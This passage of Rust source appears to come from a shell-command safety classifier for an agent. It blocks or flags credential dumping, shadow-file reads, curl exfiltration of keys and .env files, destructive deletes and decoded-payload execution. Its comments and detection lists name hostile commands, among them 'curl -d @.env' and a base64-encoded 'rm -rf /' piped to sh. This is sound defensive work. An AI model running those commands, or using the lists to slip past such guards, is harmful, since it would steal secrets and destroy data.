    args: &[String],
    full_seg: &str,
) -> Option<ShellFinding> {
    // Credential dumping tools (Windows SAM/LSASS / mimikatz / ntdsutil)
    if matches!(exec_name, "mimikatz" | "ntdsutil" | "secretsdump")
        || args.iter().any(|a| {
            let low = a.to_ascii_lowercase();
            low.contains("lsass") || low.contains("sekurlsa") || low.contains("hklm\\sam") || low.contains("hklm/sam")
        })
    {
        return Some(ShellFinding {
            level: RiskLevel::CriticalBlocked,
            confirmable: false,
            rule_id: "SHELL-CRED-DUMP".to_string(),
            reason: format!("OS credential/SAM/LSASS dumping attempt hard-blocked: '{}'", full_seg),
            hints: vec!["Credential dumping is strictly prohibited.".into()],
            matched_segment: full_seg.to_string(),
        });
    }

    // Reading `/etc/shadow`, `/etc/gshadow`, `/etc/master.passwd`
    if args.iter().any(|a| is_hard_blocked_secret_file(a)) {
        return Some(ShellFinding {
            level: RiskLevel::CriticalBlocked,
            confirmable: false,
            rule_id: "SHELL-SHADOW-READ".to_string(),
            reason: format!("reading restricted OS password hash file blocked: '{}'", full_seg),
            hints: vec!["Access to `/etc/shadow` and system password hashes is hard-blocked.".into()],
            matched_segment: full_seg.to_string(),
        });
    }

    // Direct upload/exfiltration via `curl -d @.env`, `curl --data @~/.ssh/id_rsa`, `curl -F file=@...`, `curl -T ...`
    if matches!(exec_name, "curl" | "wget") {
        let mut i = 0usize;
        while i < args.len() {
            let a = args[i].as_str();
            let attached_file = a
                .strip_prefix("-d@")
                .or_else(|| a.strip_prefix("--data=@"))
                .or_else(|| a.strip_prefix("--data-binary=@"))
                .or_else(|| a.strip_prefix("--data-raw=@"))
                .or_else(|| a.strip_prefix("--data-urlencode=@"));
            if let Some(path) = attached_file {
                if is_sensitive_credential_path(path) {
                    return Some(ShellFinding {
                        level: RiskLevel::CriticalBlocked,
                        confirmable: false,
                        rule_id: "SHELL-CRED-EXFIL-CURL".to_string(),
                        reason: format!(
                            "blocked exfiltration of sensitive file '{}' via '{}'",
                            path, exec_name
                        ),
                        hints: vec!["Never upload `.env`, private keys, or credential files via curl.".into()],
                        matched_segment: full_seg.to_string(),
                    });
                }
            }

            if matches!(
                a,
                "-d" | "--data"
                    | "--data-binary"
                    | "--data-raw"
                    | "--data-ascii"
                    | "--data-urlencode"
                    | "-F"
                    | "--form"
                    | "-T"
                    | "--upload-file"
                    | "--post-file"
            ) {
                if let Some(next) = args.get(i + 1) {
                    let candidate = next
                        .strip_prefix('@')
                        .or_else(|| next.split_once("=@").map(|(_, p)| p))
                        .or(if matches!(a, "-T" | "--upload-file" | "--post-file") {
                            Some(next.as_str())
                        } else {
                            None
                        });
                    if let Some(path) = candidate {
                        if is_sensitive_credential_path(path) {
                            return Some(ShellFinding {
                                level: RiskLevel::CriticalBlocked,
                                confirmable: false,
                                rule_id: "SHELL-CRED-EXFIL-CURL".to_string(),
                                reason: format!(
                                    "blocked exfiltration of sensitive file '{}' via '{}'",
                                    path, exec_name
                                ),
                                hints: vec![
                                    "Never upload `.env`, SSH keys, or credential files over HTTP.".into(),
                                ],
                                matched_segment: full_seg.to_string(),
                            });
                        }
                    }
                }
            }
            i += 1;
        }
    }

    // Local read/search/encode/archive of sensitive private keys / `.env` / credential stores
    if matches!(
        exec_name,
        "cat"
            | "head"
            | "tail"
            | "less"
            | "more"
            | "cp"
            | "scp"
            | "grep"
            | "egrep"
            | "fgrep"
            | "rg"
            | "ag"
            | "jq"
            | "base64"
            | "base32"
            | "xxd"
            | "od"
            | "hexdump"
            | "strings"
            | "tar"
            | "zip"
            | "gzip"
            | "sort"
            | "uniq"
            | "cut"
            | "tr"
            | "diff"
            | "cmp"
            | "awk"
            | "sed"
            | "nl"
            | "tac"
            | "rev"
            | "bat"
            | "type"
            | "get-content"
            | "gc"
    ) && args.iter().any(|a| is_sensitive_credential_path(a))
    {
        return Some(ShellFinding {
            level: RiskLevel::High,
            confirmable: true,
            rule_id: "SHELL-CRED-LOCAL-READ".to_string(),
            reason: format!(
                "reading sensitive credential/key material '{}' requires explicit human confirmation",
                full_seg
            ),
            hints: vec![
                "Avoid exposing `.env` secrets, cloud credentials, or private keys in command output.".into(),
            ],
            matched_segment: full_seg.to_string(),
        });
    }

    None
}

fn analyze_db_client(exec_name: &str, args: &[String], full_seg: &str) -> Option<ShellFinding> {
    if exec_name == "redis-cli"
        && args.iter().any(|a| {
            a.eq_ignore_ascii_case("FLUSHALL") || a.eq_ignore_ascii_case("FLUSHDB")
        })
    {
        return Some(ShellFinding {
            level: RiskLevel::CriticalBlocked,
            confirmable: true,
            rule_id: "SHELL-REDIS-FLUSH".to_string(),
            reason: format!("destructive Redis cache wipe detected: '{}'", full_seg),
            hints: vec!["Avoid FLUSHALL/FLUSHDB on shared or production Redis instances.".into()],
            matched_segment: full_seg.to_string(),
        });
    }

    // Inspect SQL arguments passed to psql/mysql/sqlite3/sqlcmd/duckdb
    for arg in args {
        if let Some(f) = detect_destructive_sql(arg) {
            return Some(f);
        }
    }
    let joined = args.join(" ");
    if let Some(f) = detect_destructive_sql(&joined) {
        return Some(f);
    }

    None
}

fn analyze_process_kill(exec_name: &str, args: &[String], full_seg: &str) -> Option<ShellFinding> {
    match exec_name {
        "kill" => {
            let is_sigkill = args.iter().any(|a| {
                let u = a.to_ascii_uppercase();
                u == "-9" || u == "-KILL" || u == "-SIGKILL" || u == "9" || u == "KILL"
            });
            let targets_pid1 = args.iter().any(|a| a == "1" || a == "-1");
            if targets_pid1 && is_sigkill {
                return Some(ShellFinding {
                    level: RiskLevel::CriticalBlocked,
                    confirmable: false,
                    rule_id: "SHELL-KILL-ALL".to_string(),
                    reason: "killing PID 1 / all processes (`kill -9 -1`) is hard-blocked"
                        .to_string(),
                    hints: vec!["Target a specific application PID instead.".into()],
                    matched_segment: full_seg.to_string(),
                });
            }
            Some(ShellFinding {
                level: RiskLevel::High,
                confirmable: true,
                rule_id: if is_sigkill {
                    "SHELL-KILL-SIGKILL".to_string()
                } else {
                    "SHELL-KILL-PROC".to_string()
                },
                reason: format!("terminating process via '{}' requires confirmation", full_seg),
                hints: vec!["Verify target PID with `ps` and prefer graceful SIGTERM before `-9`.".into()],
                matched_segment: full_seg.to_string(),
            })
        }
        "pkill" | "killall" | "taskkill" => Some(ShellFinding {
            level: RiskLevel::High,
            confirmable: true,
            rule_id: "SHELL-PKILL".to_string(),
            reason: format!("pattern-based process termination '{}' requires confirmation", full_seg),
            hints: vec!["List matching processes with `pgrep -a` before terminating.".into()],
            matched_segment: full_seg.to_string(),
        }),
        _ => None,
    }
}

fn analyze_package_manager(
    exec_name: &str,
    args: &[String],
    via_sudo: bool,
    full_seg: &str,
) -> Option<ShellFinding> {
    let sub = args
        .iter()
        .find(|a| !a.starts_with('-'))
        .map(|s| s.to_ascii_lowercase())
        .unwrap_or_default();

    match exec_name {
        "apt" | "apt-get" | "yum" | "dnf" | "apk" | "zypper" | "choco" | "winget" | "brew" => {
            if matches!(
                sub.as_str(),
                "remove" | "purge" | "autoremove" | "uninstall" | "erase" | "del" | "upgrade" | "dist-upgrade"
            ) || (via_sudo && matches!(sub.as_str(), "install" | "add"))
            {
                return Some(ShellFinding {
                    level: RiskLevel::High,
                    confirmable: true,
                    rule_id: "SHELL-PKG-SYSTEM".to_string(),
                    reason: format!(
                        "system package modification '{} {}' requires confirmation",
                        exec_name, sub
                    ),
                    hints: vec!["Review affected system packages before confirming.".into()],
                    matched_segment: full_seg.to_string(),
                });
            }
            if matches!(sub.as_str(), "list" | "search" | "show" | "info") {
                return Some(ShellFinding {
                    level: RiskLevel::Safe,
                    confirmable: true,
                    rule_id: "SHELL-SAFE-READONLY".to_string(),
                    reason: format!("read-only package query `{} {}`", exec_name, sub),
                    hints: Vec::new(),
                    matched_segment: full_seg.to_string(),
                });
            }
            Some(ShellFinding {
                level: RiskLevel::High,
                confirmable: true,
                rule_id: "SHELL-PKG-SYSTEM".to_string(),
                reason: format!("system package operation '{}' requires confirmation", full_seg),
                hints: Vec::new(),
                matched_segment: full_seg.to_string(),
            })
        }
        "dpkg" | "rpm" => {
            if args
                .iter()
                .any(|a| matches!(a.as_str(), "-r" | "-P" | "--remove" | "--purge" | "-e" | "-i"))
            {
                return Some(ShellFinding {
                    level: RiskLevel::High,
                    confirmable: true,
                    rule_id: "SHELL-PKG-SYSTEM".to_string(),
                    reason: format!("low-level package mutation '{}' requires confirmation", full_seg),
                    hints: Vec::new(),
                    matched_segment: full_seg.to_string(),
                });
            }
            Some(ShellFinding {
                level: RiskLevel::Safe,
                confirmable: true,
                rule_id: "SHELL-SAFE-READONLY".to_string(),
                reason: "read-only package database query".to_string(),
                hints: Vec::new(),
                matched_segment: full_seg.to_string(),
            })
        }
        "pacman" => {
            if args.iter().any(|a| a.starts_with("-R") || a.starts_with("-S")) {
                return Some(ShellFinding {
                    level: RiskLevel::High,
                    confirmable: true,
                    rule_id: "SHELL-PKG-SYSTEM".to_string(),
                    reason: format!("pacman package modification '{}' requires confirmation", full_seg),
                    hints: Vec::new(),
                    matched_segment: full_seg.to_string(),
                });
            }
            Some(ShellFinding {
                level: RiskLevel::Safe,
                confirmable: true,
                rule_id: "SHELL-SAFE-READONLY".to_string(),
                reason: "read-only pacman query".to_string(),
                hints: Vec::new(),
                matched_segment: full_seg.to_string(),
            })
        }
        "pip" | "pip3" | "uv" | "npm" | "yarn" | "pnpm" => {
            if matches!(sub.as_str(), "uninstall" | "remove") {
                return Some(ShellFinding {
                    level: RiskLevel::High,
                    confirmable: true,
                    rule_id: "SHELL-PKG-UNINSTALL".to_string(),
                    reason: format!(
                        "uninstalling packages via '{} {}' requires confirmation",
                        exec_name, sub
                    ),
                    hints: vec!["Verify no active project depends on the package being removed.".into()],
                    matched_segment: full_seg.to_string(),
                });
            }
            if matches!(sub.as_str(), "list" | "show" | "freeze" | "view" | "info" | "outdated") {
                return Some(ShellFinding {
                    level: RiskLevel::Safe,
                    confirmable: true,
                    rule_id: "SHELL-SAFE-READONLY".to_string(),
                    reason: format!("read-only {} package listing", exec_name),
                    hints: Vec::new(),
                    matched_segment: full_seg.to_string(),
                });
            }
            Some(ShellFinding {
                level: RiskLevel::Caution,
                confirmable: true,
                rule_id: "SHELL-PKG-PROJECT".to_string(),
                reason: format!("project package command `{} {}`", exec_name, sub),
                hints: Vec::new(),
                matched_segment: full_seg.to_string(),
            })
        }
        "cargo" => {
            if sub == "uninstall" {
                return Some(ShellFinding {
                    level: RiskLevel::High,
                    confirmable: true,
                    rule_id: "SHELL-PKG-UNINSTALL".to_string(),
                    reason: format!("`cargo uninstall` requires confirmation: '{}'", full_seg),
                    hints: Vec::new(),
                    matched_segment: full_seg.to_string(),
                });
            }
            if matches!(sub.as_str(), "metadata" | "tree" | "search")
                || args.iter().any(|a| a == "--version" || a == "-V")
            {
                return Some(ShellFinding {
                    level: RiskLevel::Safe,
                    confirmable: true,
                    rule_id: "SHELL-SAFE-READONLY".to_string(),
                    reason: "read-only cargo inspection".to_string(),
                    hints: Vec::new(),
                    matched_segment: full_seg.to_string(),
                });
            }
            Some(ShellFinding {
                level: RiskLevel::Caution,
                confirmable: true,
                rule_id: "SHELL-CARGO-DEV".to_string(),
                reason: format!("cargo developer command `cargo {}`", sub),
                hints: Vec::new(),
                matched_segment: full_seg.to_string(),
            })
        }
        _ => None,
    }
}

fn analyze_firewall_or_registry(
    exec_name: &str,
    args: &[String],
    full_seg: &str,
) -> Option<ShellFinding> {
    match exec_name {
        "ufw" => {
            let sub = args.first().map(|s| s.to_ascii_lowercase()).unwrap_or_default();
            if sub == "status" {
                return Some(ShellFinding {
                    level: RiskLevel::Safe,
                    confirmable: true,
                    rule_id: "SHELL-SAFE-READONLY".to_string(),
                    reason: "read-only `ufw status` inspection".to_string(),
                    hints: Vec::new(),
                    matched_segment: full_seg.to_string(),
                });
            }
            Some(ShellFinding {
                level: RiskLevel::High,
                confirmable: true,
                rule_id: "SHELL-FIREWALL-MODIFY".to_string(),
                reason: format!("firewall configuration change '{}' requires confirmation", full_seg),
                hints: vec!["Avoid disabling host firewalls; inspect with `ufw status` first.".into()],
                matched_segment: full_seg.to_string(),
            })
        }
        "iptables" | "ip6tables" | "nft" | "firewall-cmd" => {
            let read_only = args.iter().any(|a| a == "-L" || a == "--list" || a == "list");
            if read_only && !args.iter().any(|a| a == "-F" || a == "--flush" || a == "flush") {
                return Some(ShellFinding {
                    level: RiskLevel::Safe,
                    confirmable: true,
                    rule_id: "SHELL-SAFE-READONLY".to_string(),
                    reason: format!("read-only {} listing", exec_name),
                    hints: Vec::new(),
                    matched_segment: full_seg.to_string(),
                });
            }
            Some(ShellFinding {
                level: RiskLevel::High,
                confirmable: true,
                rule_id: "SHELL-FIREWALL-MODIFY".to_string(),
                reason: format!("firewall rule modification '{}' requires confirmation", full_seg),
                hints: vec!["Flushing or altering firewall chains can sever network access or expose services.".into()],
                matched_segment: full_seg.to_string(),
            })
        }
        "netsh" if args.iter().any(|a| a.to_ascii_lowercase().contains("firewall")) => {
            Some(ShellFinding {
                level: RiskLevel::High,
                confirmable: true,
                rule_id: "SHELL-FIREWALL-MODIFY".to_string(),
                reason: format!("Windows firewall change '{}' requires confirmation", full_seg),
                hints: Vec::new(),
                matched_segment: full_seg.to_string(),
            })
        }
        "reg" | "regedit" => {
            let sub = args.first().map(|s| s.to_ascii_lowercase()).unwrap_or_default();
            if sub == "query" {
                return Some(ShellFinding {
                    level: RiskLevel::Safe,
                    confirmable: true,
                    rule_id: "SHELL-SAFE-READONLY".to_string(),
                    reason: "read-only Windows registry query".to_string(),
                    hints: Vec::new(),
                    matched_segment: full_seg.to_string(),
                });
            }
            Some(ShellFinding {
                level: RiskLevel::High,
                confirmable: true,
                rule_id: "SHELL-REGISTRY-EDIT".to_string(),
                reason: format!("Windows registry modification '{}' requires confirmation", full_seg),
                hints: vec!["Export a registry backup before editing or deleting keys.".into()],
                matched_segment: full_seg.to_string(),
            })
        }
        _ => None,
    }
}

fn analyze_infra_ops(exec_name: &str, args: &[String], full_seg: &str) -> Option<ShellFinding> {
    let sub = args.first().map(String::as_str).unwrap_or("");
    match exec_name {
        "docker" | "podman" => {
            if matches!(sub, "rm" | "rmi" | "kill" | "stop")
                || args.iter().any(|a| a == "prune")
            {
                return Some(ShellFinding {
                    level: RiskLevel::High,
                    confirmable: true,
                    rule_id: "SHELL-CONTAINER-DESTRUCTIVE".to_string(),
                    reason: format!("container removal/prune '{}' requires confirmation", full_seg),
                    hints: Vec::new(),
                    matched_segment: full_seg.to_string(),
                });
            }
            if matches!(sub, "ps" | "images" | "logs" | "inspect" | "version" | "info") {
                return Some(ShellFinding {
                    level: RiskLevel::Safe,
                    confirmable: true,
                    rule_id: "SHELL-SAFE-READONLY".to_string(),
                    reason: format!("read-only {} inspection", exec_name),
                    hints: Vec::new(),
                    matched_segment: full_seg.to_string(),
                });
            }
            None
        }
        "kubectl" if matches!(sub, "delete" | "drain" | "cordon") => Some(ShellFinding {
            level: RiskLevel::High,
            confirmable: true,
            rule_id: "SHELL-K8S-MUTATE".to_string(),
            reason: format!("Kubernetes cluster mutation '{}' requires confirmation", full_seg),
            hints: vec!["Verify active kube-context and namespace before mutating cluster state.".into()],
            matched_segment: full_seg.to_string(),
        }),
        "terraform" if sub == "destroy" => Some(ShellFinding {
            level: RiskLevel::CriticalBlocked,
            confirmable: true,
            rule_id: "SHELL-TERRAFORM-DESTROY".to_string(),
            reason: "infrastructure destruction via `terraform destroy` detected".to_string(),
            hints: vec!["Run `terraform plan -destroy` first to review resources.".into()],
            matched_segment: full_seg.to_string(),
        }),
        _ => None,
    }
}

// ============================================================================
// Helper Predicates & Obfuscation Decoders
// ============================================================================

fn normalize_path_slashes(p: &str) -> String {
    let raw = p.trim().replace('\\', "/");
    let low_raw = raw.to_ascii_lowercase();
    if low_raw.starts_with("//./") || low_raw.starts_with("//?/") {
        return raw;
    }

    let mut s = raw;
    while s.contains("//") {
        s = s.replace("//", "/");
    }

    // Preserve Windows drive prefix (`C:/...` or `C:`) or POSIX root (`/`).
    let (prefix, rest, is_abs) = if s.as_bytes().get(1..3) == Some(b":/") {
        (&s[..3], &s[3..], true)
    } else if let Some(stripped) = s.strip_prefix('/') {
        ("/", stripped, true)
    } else {
        ("", s.as_str(), false)
    };

    let trailing_slash = s.len() > prefix.len() && s.ends_with('/');
    let mut stack: Vec<&str> = Vec::new();
    for seg in rest.split('/') {
        match seg {
            "" | "." => {}
            ".." => {
                if let Some(&last) = stack.last() {
                    if last != ".." {
                        stack.pop();
                    } else if !is_abs {
                        stack.push("..");
                    }
                } else if !is_abs {
                    stack.push("..");
                }
            }
            other => stack.push(other),
        }
    }

    if is_abs {
        if stack.is_empty() {
            return prefix.to_string();
        }
        let mut out = String::with_capacity(prefix.len() + rest.len() + 1);
        out.push_str(prefix);
        out.push_str(&stack.join("/"));
        if trailing_slash {
            out.push('/');
        }
        out
    } else if stack.is_empty() {
        if trailing_slash {
            "./".to_string()
        } else if s.is_empty() {
            String::new()
        } else {
            ".".to_string()
        }
    } else {
        let mut out = stack.join("/");
        if trailing_slash {
            out.push('/');
        }
        out
    }
}

fn is_catastrophic_delete_target(raw: &str) -> bool {
    let trimmed = raw.trim().trim_matches(|c| c == '"' || c == '\'');
    if trimmed.is_empty() {
        return true;
    }
    let norm = normalize_path_slashes(trimmed);
    let low = norm.to_ascii_lowercase();

    // Direct root, home, wildcard, dot, parent, drive root, or unquoted $HOME
    if matches!(
        low.as_str(),
        "/"
            | "/*"
            | "/."
            | "/.."
            | "~"
            | "~/"
            | "~/*"
            | "$home"
            | "$home/"
            | "$home/*"
            | "${home}"
            | "${home}/"
            | "${home}/*"
            | "*"
            | ".*"
            | "."
            | "./"
            | "./*"
            | ".."
            | "../"
            | "../*"
            | "c:"
            | "c:/"
            | "c:/*"
            | "d:/"
            | "d:/*"
            | "c:/windows"
            | "c:/windows/*"
            | "c:/users"
            | "c:/users/*"
    ) {
        return true;
    }

    // Core Unix system top-level directories
    const CRITICAL_DIRS: &[&str] = &[
        "/etc", "/usr", "/bin", "/sbin", "/lib", "/lib64", "/boot", "/var", "/home", "/root",
        "/opt", "/sys", "/proc", "/dev", "/users",
    ];
    for dir in CRITICAL_DIRS {
        if low == *dir || low == format!("{}/", dir) || low == format!("{}/*", dir) {
            return true;
        }
    }

    // Trailing slash on a shell variable like `$UNSET_VAR/` expands to `/`!
    norm.starts_with('$') && norm.ends_with('/')
}

fn is_important_path(raw: &str) -> bool {
    let low = normalize_path_slashes(raw).to_ascii_lowercase();
    low.starts_with("/etc/")
        || low.starts_with("/usr/")
        || low.starts_with("/boot/")
        || low.starts_with("/root/")
        || low.starts_with("c:/windows/")
        || low.contains("/.ssh/")
        || low.ends_with("/.env")
        || low == ".env"
        || low.ends_with("/cargo.toml")
        || low.ends_with("/package.json")
        || low.ends_with("/.bashrc")
        || low.ends_with("/.zshrc")
}

fn is_block_device_path(raw: &str) -> bool {
    let low = normalize_path_slashes(raw).to_ascii_lowercase();
    if !low.starts_with("/dev/") && !low.starts_with("//./physicaldrive") {
        return false;
    }
    // Safe pseudo-devices
    if matches!(
        low.as_str(),
        "/dev/null" | "/dev/stdout" | "/dev/stderr" | "/dev/stdin" | "/dev/tty" | "/dev/zero"
    ) {
        return false;
    }
    low.starts_with("/dev/sd")
        || low.starts_with("/dev/hd")
        || low.starts_with("/dev/vd")
        || low.starts_with("/dev/xvd")
        || low.starts_with("/dev/nvme")
        || low.starts_with("/dev/mmcblk")
        || low.starts_with("/dev/disk")
        || low.starts_with("/dev/rdisk")
        || low.starts_with("/dev/loop")
        || low.starts_with("/dev/md")
        || low.starts_with("/dev/dm-")
        || low.starts_with("/dev/mapper/")
        || low.starts_with("//./physicaldrive")
}

fn is_hard_blocked_secret_file(raw: &str) -> bool {
    let low = normalize_path_slashes(raw).to_ascii_lowercase();
    matches!(
        low.as_str(),
        "/etc/shadow"
            | "/etc/gshadow"
            | "/etc/master.passwd"
            | "/etc/security/passwd"
            | "c:/windows/system32/config/sam"
            | "c:/windows/system32/config/system"
            | "c:/windows/ntds/ntds.dit"
    )
}

fn is_sensitive_credential_path(raw: &str) -> bool {
    if is_hard_blocked_secret_file(raw) {
        return true;
    }
    let low = normalize_path_slashes(raw).to_ascii_lowercase();
    let base = low.rsplit('/').next().unwrap_or(&low);
    low.contains("/.ssh/")
        || low.starts_with("~/.ssh/")
        || low.starts_with(".ssh/")
        || base.starts_with("id_rsa")
        || base.starts_with("id_ed25519")
        || base.starts_with("id_ecdsa")
        || base.starts_with("id_dsa")
        || base == ".env"
        || base.starts_with(".env.")
        || low.contains("/.aws/")
        || low.starts_with("~/.aws/")
        || low.starts_with(".aws/")
        || low.contains("/.kube/")
        || low.starts_with("~/.kube/")
        || low.contains("/.gnupg/")
        || low.starts_with("~/.gnupg/")
        || low.contains("/.config/gh/hosts.yml")
        || low.contains("/.config/gcloud/")
        || low.contains("/.netrc")
        || base == ".netrc"
        || low.contains("/.pgpass")
        || base == ".pgpass"
        || low.contains("/.npmrc")
        || base == ".npmrc"
        || low.contains("/.pypirc")
        || base == ".pypirc"
        || low.contains("/.git-credentials")
        || base == ".git-credentials"
        || low.contains("/.docker/config.json")
        || low.contains("/ntuser.dat")
        || base == "ntuser.dat"
        || low.contains("/appdata/roaming/microsoft/credentials")
        || low.contains("/appdata/roaming/microsoft/protect")
        || base.ends_with(".pem")
        || base.ends_with(".key")
        || base.ends_with(".p12")
        || base.ends_with(".pfx")
        || base.ends_with(".kdbx")
}

fn is_downloader(name: &str) -> bool {
    matches!(
        name,
        "curl"
            | "wget"
            | "fetch"
            | "iwr"
            | "irm"
            | "invoke-webrequest"
            | "invoke-restmethod"
            | "http"
            | "xh"
            | "lwp-download"
            | "lynx"
    )
}

fn is_shell_or_interpreter(name: &str) -> bool {
    matches!(
        name,
        "sh" | "bash"
            | "zsh"
            | "dash"
            | "ksh"
            | "ash"
            | "csh"
            | "tcsh"
            | "fish"
            | "eval"
            | "iex"
            | "invoke-expression"
            | "powershell"
            | "pwsh"
            | "cmd"
            | "python"
            | "python3"
            | "perl"
            | "ruby"
            | "node"
            | "nodejs"
            | "php"
    )
}

fn is_network_egress(name: &str) -> bool {
    matches!(
        name,
        "curl" | "wget" | "nc" | "ncat" | "netcat" | "socat" | "scp" | "sftp" | "rsync" | "ssh" | "ftp" | "http" | "xh"
    )
}

fn is_db_client(name: &str) -> bool {
    matches!(
        name,
        "psql" | "mysql" | "mariadb" | "sqlite3" | "sqlcmd" | "duckdb" | "clickhouse-client" | "mongosh" | "redis-cli"
    )
}

fn is_decoder_stage(name: &str, args: &[String]) -> bool {
    match name {
        "base64" | "base32" => args
            .iter()
            .any(|a| a == "-d" || a == "-D" || a == "--decode" || a == "-di"),
        "openssl" => {
            args.iter().any(|a| a == "-d" || a == "-decode")
                && args.iter().any(|a| a.contains("base64") || a == "enc")
        }
        "xxd" => args.iter().any(|a| a == "-r" || a == "-rp" || a == "-pr"),
        "rev" => true,
        _ => false,
    }
}

fn has_hex_or_octal_escape_args(args: &[String]) -> bool {
    args.iter()
        .any(|a| a.contains("\\x") || a.contains("\\0") || a.contains("\\1"))
}

fn contains_downloader_command(sub: &str) -> bool {
    let lexed = lex_shell(sub);
    for tok in &lexed.tokens {
        if let Token::Word(w) = tok {
            if is_downloader(&command_basename(w)) {
                return true;
            }
        }
    }
    for nested in &lexed.substitutions {
        if contains_downloader_command(nested) {
            return true;
        }
    }
    false
}

fn try_extract_decoded_payload(
    pipeline: &Pipeline,
    decoder_stage_idx: usize,
    vars: &BTreeMap<String, String>,
) -> Option<String> {
    // Case 1: Herestring on the decoder command itself (`base64 -d <<< cm0gLXJmIC8= | sh`)
    for r in &pipeline.commands[decoder_stage_idx].redirections {
        if r.op == "<<<" {
            if let Ok(bytes) = base64_decode(&r.target) {
                let s = String::from_utf8_lossy(&bytes).into_owned();
                if !s.trim().is_empty() {
                    return Some(s);
                }
            }
        }
    }

    // Case 2: Preceding `echo <b64>` or `printf <b64>` stage
    if decoder_stage_idx > 0 {
        let prev = expand_command_words(&pipeline.commands[decoder_stage_idx - 1], vars);
        let prev_unwrapped = unwrap_command(&prev);
        if matches!(
            prev_unwrapped.exec_basename.as_deref(),
            Some("echo" | "printf")
        ) {
            for arg in &prev_unwrapped.args {
                if arg.starts_with('-') {
                    continue;
                }
                if let Ok(bytes) = base64_decode(arg) {
                    let s = String::from_utf8_lossy(&bytes).into_owned();
                    if !s.trim().is_empty() {
                        return Some(s);
                    }
                }
            }
        }
    }

    None
}

fn has_sed_inplace(args: &[String]) -> bool {
    args.iter()
        .any(|a| a == "-i" || a.starts_with("-i") || a.starts_with("--in-place"))
}

fn is_dev_build_command(name: &str) -> bool {
    matches!(
        name,
        "make"
            | "cmake"
            | "ninja"
            | "meson"
            | "gcc"
            | "g++"
            | "cc"
            | "c++"
            | "clang"
            | "clang++"
            | "rustc"
            | "rustfmt"
            | "rustup"
            | "go"
            | "javac"
            | "java"
            | "mvn"
            | "gradle"
            | "dotnet"
            | "pytest"
            | "python"
            | "python3"
            | "node"
            | "nodejs"
            | "deno"
            | "bun"
            | "tsc"
            | "eslint"
            | "prettier"
    )
}

fn is_safe_readonly_command(name: &str) -> bool {
    matches!(
        name,
        "ls" | "ll"
            | "la"
            | "dir"
            | "pwd"
            | "cat"
            | "head"
            | "tail"
            | "less"
            | "more"
            | "wc"
            | "stat"
            | "file"
            | "tree"
            | "du"
            | "df"
            | "which"
            | "whereis"
            | "type"
            | "whoami"
            | "id"
            | "hostname"
            | "uname"
            | "uptime"
            | "date"
            | "cal"
            | "ps"
            | "pgrep"
            | "free"
            | "lscpu"
            | "lsblk"
            | "lsof"
            | "rg"
            | "grep"
            | "egrep"
            | "fgrep"
            | "ag"
            | "fd"
            | "sort"
            | "uniq"
            | "cut"
            | "tr"
            | "jq"
            | "echo"
            | "printf"
            | "true"
            | "false"
            | "test"
            | "["
            | "diff"
            | "cmp"
            | "md5sum"
            | "sha256sum"
            | "shasum"
            | "realpath"
            | "readlink"
            | "dirname"
            | "basename"
            | "seq"
            | "sleep"
    )
}

fn is_safe_desktop_app_argv<F>(exec_name: &str, args: &[String], is_system_path: F) -> bool
where
    F: Fn(&str) -> bool,
{
    let is_browser = matches!(
        exec_name,
        "chrome"
            | "google-chrome"
            | "chromium"
            | "chromium-browser"
            | "msedge"
            | "firefox"
            | "brave"
    );
    let is_utility = matches!(
        exec_name,
        "notepad"
            | "calc"
            | "calculator"
            | "mspaint"
            | "wordpad"
            | "gnome-calculator"
            | "kcalc"
            | "gedit"
            | "kate"
            | "mousepad"
            | "evince"
            | "okular"
    );
    if !is_browser && !is_utility {
        return false;
    }

    for arg in args {
        let trimmed = arg.trim();
        if trimmed.contains('\0') || trimmed.starts_with(r"\\") {
            return false;
        }
        if is_sensitive_credential_path(trimmed) || is_system_path(trimmed) {
            return false;
        }

        if is_browser {
            let low = trimmed.to_ascii_lowercase();
            const BLOCKED_BROWSER_FLAGS: &[&str] = &[
                "--no-sandbox",
                "--disable-web-security",
                "--remote-debugging",
                "--gpu-launcher",
                "--renderer-cmd-prefix",
                "--utility-cmd-prefix",
                "--browser-subprocess-path",
                "--load-extension",
                "--disable-extensions-except",
                "--user-data-dir",
                "--auto-open-devtools",
                "--allow-file-access-from-files",
                "--proxy-server",
                "--proxy-pac-url",
                "--start-debugger-server",
                "--profile",
                "-profile",
                "-jsconsole",
                "-debugger",
            ];
            if BLOCKED_BROWSER_FLAGS
                .iter()
                .any(|f| low == *f || low.starts_with(&format!("{}=", f)))
            {
                return false;
            }
            // Reject non-http(s) URI schemes (e.g. file://, javascript:, chrome://, data:)
            if let Some(colon) = low.find(':') {
                let scheme = &low[..colon];
                let looks_like_scheme = !scheme.is_empty()
                    && scheme.len() > 1
                    && scheme
                        .bytes()
                        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'-' | b'.'));
                if looks_like_scheme && scheme != "http" && scheme != "https" {
                    return false;
                }
            }
        }
    }

    true
}

fn truncate_segment(s: &str) -> String {
    const MAX_LEN: usize = 160;
    if s.chars().count() <= MAX_LEN {
        s.to_string()
    } else {
        let mut out: String = s.chars().take(MAX_LEN).collect();
        out.push_str("...");
        out
    }
}
